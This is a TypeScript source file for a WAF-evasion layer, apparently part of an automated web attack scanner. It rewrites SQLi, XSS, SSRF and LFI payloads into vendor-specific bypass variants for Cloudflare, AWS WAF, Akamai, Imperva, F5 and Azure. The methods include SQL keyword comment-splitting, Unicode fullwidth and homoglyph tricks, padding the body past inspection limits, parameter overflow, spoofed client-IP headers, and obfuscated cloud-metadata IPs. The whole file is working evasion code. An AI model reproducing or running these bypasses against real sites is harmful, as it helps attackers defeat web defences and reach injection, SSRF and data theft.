import type { WAFProfile } from '../recon-dynamic/waf-detector';
import { to_fullwidth, nfkc_collision_variants } from './unicode-bypass';

export type PayloadCategory =
  | 'sqli'
  | 'xss'
  | 'ssti'
  | 'cmdi'
  | 'xxe'
  | 'ssrf'
  | 'lfi'
  | 'rce'
  | 'nosqli';

export interface RequestModifiers {
  headers: Record<string, string>;
  use_chunked: boolean;
  http_version: '1.0' | '1.1' | '2.0';
  content_type_override?: string;
  body_encoding?: 'json' | 'form' | 'multipart' | 'xml';
  delay_ms: number;
  jitter_ms: number;
  add_noise_headers?: boolean;
}

export interface EvasionResult {
  payload: string;
  request_modifiers: RequestModifiers;
  strategy_used: string;
  confidence_penalty: number;
}

/**
 * 모든 취약점 카테고리의 페이로드가 이 레이어를 통과해 벤더별 변형으로 확장됨.
 */
export class WAFEvasionLayer {
  constructor(private profile: WAFProfile) {}

  generate_evasion_variants(
    payload: string,
    category: PayloadCategory,
    max_variants = 8,
  ): EvasionResult[] {
    if (!this.profile.detected) {
      return [
        {
          payload,
          request_modifiers: this.base_modifiers(),
          strategy_used: 'NONE',
          confidence_penalty: 0,
        },
      ];
    }

    const variants: EvasionResult[] = [];

    variants.push(...this.common_evasion(payload, category));

    switch (this.profile.vendor) {
      case 'cloudflare':
        variants.push(...this.cloudflare_bypass(payload, category));
        break;
      case 'aws_waf':
        variants.push(...this.aws_waf_bypass(payload, category));
        break;
      case 'akamai':
        variants.push(...this.akamai_bypass(payload, category));
        break;
      case 'imperva':
        variants.push(...this.imperva_bypass(payload, category));
        break;
      case 'f5_bigip':
        variants.push(...this.f5_bypass(payload, category));
        break;
      case 'azure_frontdoor':
        variants.push(...this.azure_bypass(payload, category));
        break;
    }

    const unique = [...new Map(variants.map((v) => [v.payload + v.strategy_used, v])).values()];
    return unique
      .sort((a, b) => a.confidence_penalty - b.confidence_penalty)
      .slice(0, max_variants);
  }

  // ────── 공통 우회 ──────
  private common_evasion(payload: string, category: PayloadCategory): EvasionResult[] {
    const results: EvasionResult[] = [];
    const s = this.profile.bypass_strategy;

    if (s.preferred_encodings.includes('url')) {
      results.push({
        payload: this.url_encode_selective(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'URL_ENCODE_SELECTIVE',
        confidence_penalty: 0.05,
      });
    }

    if (s.preferred_encodings.includes('double_url')) {
      results.push({
        payload: this.double_url_encode(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'DOUBLE_URL_ENCODE',
        confidence_penalty: 0.1,
      });
    }

    if (s.preferred_encodings.includes('html_entity')) {
      results.push({
        payload: this.html_entity_encode(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'HTML_ENTITY',
        confidence_penalty: 0.08,
      });
    }

    if (s.preferred_encodings.includes('unicode')) {
      // (a) 호모글리프: exact-match/시그니처 필터 회피(서버 정규화 없어도 동작하나 의미가 바뀜).
      results.push({
        payload: this.unicode_confusables(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'UNICODE_HOMOGLYPH',
        confidence_penalty: 0.15,
      });
      // (b) NFKC 전각 정규화 우회 (2025 트렌드): WAF는 전각을 못 잡지만
      //     서버가 NFKC 정규화하면 원래 페이로드로 복원된다. 왕복 보장 변형 중 대표 하나.
      const nfkc = nfkc_collision_variants(payload)[0];
      if (nfkc) {
        results.push({
          payload: nfkc,
          request_modifiers: this.base_modifiers(),
          strategy_used: 'UNICODE_NFKC_NORMALIZATION',
          confidence_penalty: 0.12,
        });
      }
    }

    if (s.case_mutation && (category === 'sqli' || category === 'xss')) {
      results.push({
        payload: this.case_mutate(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'CASE_MUTATION',
        confidence_penalty: 0.07,
      });
    }

    if (s.comment_injection && category === 'sqli') {
      results.push({
        payload: this.sql_comment_inject(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'SQL_COMMENT_INJECT',
        confidence_penalty: 0.1,
      });
    }

    if (s.whitespace_variants && category === 'sqli') {
      results.push({
        payload: this.whitespace_obfuscate(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'WHITESPACE_VARIANTS',
        confidence_penalty: 0.08,
      });
    }

    if (s.use_chunked_encoding) {
      results.push({
        payload,
        request_modifiers: {
          ...this.base_modifiers(),
          use_chunked: true,
          headers: { 'Transfer-Encoding': 'chunked' },
        },
        strategy_used: 'CHUNKED_TRANSFER',
        confidence_penalty: 0.05,
      });
    }

    return results;
  }

  // ────── Cloudflare 우회 ──────
  private cloudflare_bypass(payload: string, category: PayloadCategory): EvasionResult[] {
    const results: EvasionResult[] = [];

    if (category === 'xss') {
      // 전체 페이로드를 전각으로 변환 — 서버 NFKC 정규화 시 원본으로 복원.
      results.push({
        payload: to_fullwidth(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'CF_UNICODE_FULLWIDTH',
        confidence_penalty: 0.13,
      });
    }

    if (category === 'sqli' || category === 'xss') {
      results.push({
        payload: this.json_unicode_escape(payload),
        request_modifiers: {
          ...this.base_modifiers(),
          content_type_override: 'application/json',
          body_encoding: 'json',
        },
        strategy_used: 'CF_JSON_UNICODE_ESCAPE',
        confidence_penalty: 0.18,
      });
    }

    if (category === 'lfi' || category === 'ssrf') {
      results.push({
        payload: payload.replace(/\//g, '%2f').replace(/\.\./g, '%2e%2e'),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'CF_PATH_NORMALIZATION_BYPASS',
        confidence_penalty: 0.12,
      });
    }

    results.push({
      payload,
      request_modifiers: {
        ...this.base_modifiers(),
        content_type_override: 'text/plain',
      },
      strategy_used: 'CF_CONTENT_TYPE_PLAIN',
      confidence_penalty: 0.1,
    });

    results.push({
      payload,
      request_modifiers: {
        ...this.base_modifiers(),
        add_noise_headers: true,
        headers: {
          'X-Forwarded-For': '127.0.0.1',
          'X-Real-IP': '127.0.0.1',
          'X-Originating-IP': '127.0.0.1',
          'CF-Connecting-IP': '127.0.0.1',
          'True-Client-IP': '127.0.0.1',
        },
      },
      strategy_used: 'CF_IP_HEADER_SPOOF',
      confidence_penalty: 0.2,
    });

    return results;
  }

  // ────── AWS WAF 우회 ──────
  private aws_waf_bypass(payload: string, category: PayloadCategory): EvasionResult[] {
    const results: EvasionResult[] = [];

    if (category === 'sqli') {
      const broken = payload
        .replace(/SELECT/gi, 'SEL/**/ECT')
        .replace(/UNION/gi, 'UN/**/ION')
        .replace(/WHERE/gi, 'WH/**/ERE')
        .replace(/FROM/gi, 'FR/**/OM')
        .replace(/INSERT/gi, 'INS/**/ERT')
        .replace(/DROP/gi, 'DR/**/OP');
      results.push({
        payload: broken,
        request_modifiers: this.base_modifiers(),
        strategy_used: 'AWS_KEYWORD_COMMENT_BREAK',
        confidence_penalty: 0.12,
      });

      // AWS WAF는 기본 10KB 초과 바디 미검사
      const padding = 'A'.repeat(10241);
      results.push({
        payload: `${padding}&attack=${encodeURIComponent(payload)}`,
        request_modifiers: {
          ...this.base_modifiers(),
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        },
        strategy_used: 'AWS_BODY_SIZE_OVERFLOW',
        confidence_penalty: 0.25,
      });

      results.push({
        payload: JSON.stringify({ query: payload, extra: null }),
        request_modifiers: {
          ...this.base_modifiers(),
          content_type_override: 'application/json',
          body_encoding: 'json',
        },
        strategy_used: 'AWS_JSON_BODY_SMUGGLING',
        confidence_penalty: 0.15,
      });

      results.push({
        payload: this.hex_encode_strings(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'AWS_HEX_ENCODE',
        confidence_penalty: 0.18,
      });
    }

    if (category === 'xss') {
      results.push({
        payload: payload.replace(/<script/gi, '<svg/onload=').replace(/<\/script>/gi, '>'),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'AWS_SVG_ONLOAD_BYPASS',
        confidence_penalty: 0.1,
      });
    }

    if (category === 'ssrf') {
      results.push({
        payload: this.ssrf_encoding_bypass(payload),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'AWS_SSRF_IP_OBFUSCATION',
        confidence_penalty: 0.2,
      });
    }

    return results;
  }

  // ────── Akamai 우회 ──────
  private akamai_bypass(payload: string, category: PayloadCategory): EvasionResult[] {
    const results: EvasionResult[] = [];

    results.push({
      payload,
      request_modifiers: {
        ...this.base_modifiers(),
        headers: {
          Pragma: 'no-cache',
          'Cache-Control': 'no-cache, no-store',
        },
      },
      strategy_used: 'AKAMAI_PRAGMA_HEADER',
      confidence_penalty: 0.08,
    });

    results.push({
      payload,
      request_modifiers: {
        ...this.base_modifiers(),
        use_chunked: true,
        delay_ms: 1500,
        jitter_ms: 500,
      },
      strategy_used: 'AKAMAI_SLOW_POST',
      confidence_penalty: 0.15,
    });

    if (category === 'sqli' || category === 'xss') {
      results.push({
        payload: `------boundary\r\nContent-Disposition: form-data; name="data"\r\n\r\n${payload}\r\n------boundary--`,
        request_modifiers: {
          ...this.base_modifiers(),
          content_type_override: 'multipart/form-data; boundary=----boundary',
          body_encoding: 'multipart',
        },
        strategy_used: 'AKAMAI_MULTIPART_CONFUSION',
        confidence_penalty: 0.2,
      });
    }

    return results;
  }

  private imperva_bypass(payload: string, category: PayloadCategory): EvasionResult[] {
    const results: EvasionResult[] = [];

    if (category === 'sqli') {
      results.push({
        payload: `normal_value&attack_param=${encodeURIComponent(payload)}`,
        request_modifiers: {
          ...this.base_modifiers(),
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        },
        strategy_used: 'IMPERVA_HPP',
        confidence_penalty: 0.15,
      });
    }

    results.push({
      payload: payload.replace(/'/g, '%u0027').replace(/"/g, '%u0022'),
      request_modifiers: this.base_modifiers(),
      strategy_used: 'IMPERVA_ASPNET_UNICODE',
      confidence_penalty: 0.18,
    });

    return results;
  }

  private f5_bypass(payload: string, _category: PayloadCategory): EvasionResult[] {
    const results: EvasionResult[] = [];

    results.push({
      payload,
      request_modifiers: { ...this.base_modifiers(), http_version: '1.0' },
      strategy_used: 'F5_HTTP10_DOWNGRADE',
      confidence_penalty: 0.1,
    });

    const many_params = Array.from({ length: 100 }, (_, i) => `p${i}=v${i}`).join('&');
    results.push({
      payload: `${many_params}&target=${encodeURIComponent(payload)}`,
      request_modifiers: this.base_modifiers(),
      strategy_used: 'F5_PARAMETER_LIMIT_OVERFLOW',
      confidence_penalty: 0.2,
    });

    return results;
  }

  private azure_bypass(payload: string, _category: PayloadCategory): EvasionResult[] {
    return [
      {
        payload: payload.replace(/SELECT/gi, 'SE\nLECT'),
        request_modifiers: this.base_modifiers(),
        strategy_used: 'AZURE_OWASP_CRS_GAP',
        confidence_penalty: 0.15,
      },
    ];
  }

  // ────── 페이로드 변형 헬퍼 ──────
  private sql_comment_inject(payload: string): string {
    return payload
      .replace(/\s+/g, '/**/')
      .replace(/SELECT/gi, 'SE/**/LECT')
      .replace(/UNION/gi, 'UN/**/ION')
      .replace(/WHERE/gi, 'WH/**/ERE')
      .replace(/AND/gi, 'A/**/ND')
      .replace(/OR/gi, 'O/**/R');
  }

  private whitespace_obfuscate(payload: string): string {
    const alternatives = ['\t', '\n', '\r', '\x0b', '\x0c'];
    const alt = alternatives[Math.floor(Math.random() * alternatives.length)];
    return payload.replace(/ /g, alt);
  }

  private case_mutate(payload: string): string {
    return payload
      .split('')
      .map((c, i) => (i % 2 === 0 ? c.toUpperCase() : c.toLowerCase()))
      .join('');
  }

  private url_encode_selective(payload: string): string {
    return payload
      .replace(/'/g, '%27')
      .replace(/"/g, '%22')
      .replace(/</g, '%3C')
      .replace(/>/g, '%3E')
      .replace(/ /g, '%20');
  }

  private double_url_encode(payload: string): string {
    return payload
      .replace(/'/g, '%2527')
      .replace(/"/g, '%2522')
      .replace(/</g, '%253C')
      .replace(/>/g, '%253E');
  }

  private html_entity_encode(payload: string): string {
    return payload
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#x27;');
  }

  private unicode_confusables(payload: string): string {
    return payload
      .replace(/o/gi, 'ο')
      .replace(/a/gi, 'а')
      .replace(/e/gi, 'е');
  }

  private json_unicode_escape(payload: string): string {
    return payload
      .split('')
      .map((c) => {
        const code = c.charCodeAt(0);
        if (code > 127 || /[<>"'&\\]/.test(c)) {
          return `\\u${code.toString(16).padStart(4, '0')}`;
        }
        return c;
      })
      .join('');
  }

  private hex_encode_strings(payload: string): string {
    return payload.replace(/'([^']+)'/g, (_match, str: string) => {
      const hex = Buffer.from(str).toString('hex');
      return `0x${hex}`;
    });
  }

  private ssrf_encoding_bypass(payload: string): string {
    return payload
      .replace('169.254.169.254', '0251.0376.0251.0376') // 8진수
      .replace('127.0.0.1', '2130706433')
      .replace('localhost', '0x7f000001');
  }

  private base_modifiers(): RequestModifiers {
    const s = this.profile.bypass_strategy;
    return {
      headers: {},
      use_chunked: s.use_chunked_encoding,
      http_version: s.http_version,
      delay_ms: s.request_delay_ms,
      jitter_ms: s.jitter_ms,
    };
  }
}
